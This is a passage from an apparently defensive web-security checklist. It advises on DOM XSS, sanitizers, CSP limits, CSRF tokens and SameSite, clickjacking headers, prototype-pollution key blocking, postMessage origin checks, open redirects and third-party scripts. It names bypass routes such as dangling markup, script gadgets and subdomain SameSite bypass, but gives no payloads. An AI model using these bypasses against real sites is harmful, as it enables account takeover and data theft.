4. **DOM XSS never touches the server.** Use `textContent`, sanitize right before the sink, and enforce **Trusted Types**.
5. **For HTML you mean to keep, use a real sanitizer** (DOMPurify in the browser, nh3 on the server), keep it updated, and never edit its output. Regex sanitizers lose.
6. **Strict nonce CSP is the safety net, not the fix.** It blocks injected scripts and handlers, but not HTML-only injection, dangling markup or gadgets.
7. **CSRF works because browsers attach cookies to requests other sites start.** Layer SameSite=Lax + `__Host-`, an **exact**-origin check, and an HMAC session-bound token. Never change state on GET. None of it survives XSS.
8. **Same-site is not same-origin.** A compromised subdomain bypasses SameSite; only exact-origin checks and tokens stop it.
9. **Stop clickjacking with `frame-ancestors 'none'`** (plus `X-Frame-Options: DENY`), not JavaScript.
10. **Prototype pollution needs a source and a gadget: fix both.** Block `__proto__`/`constructor`/`prototype`, use own keys and null-prototype objects, and check `Object.hasOwn` for anything security-related.
11. **`postMessage`: exact origin set, check `e.source`, validate data, explicit target origin.** Substring checks always lose.
12. **Open redirects are chain links** (OAuth token theft, SSRF and SameSite bypass). Allow only same-origin relative paths, or map IDs to paths.
13. **Every third-party script runs as your users.** Self-host or use SRI, and keep them off sensitive pages.
14. **Only test what you're allowed to**, use harmless proofs, and clean up stored payloads at once.
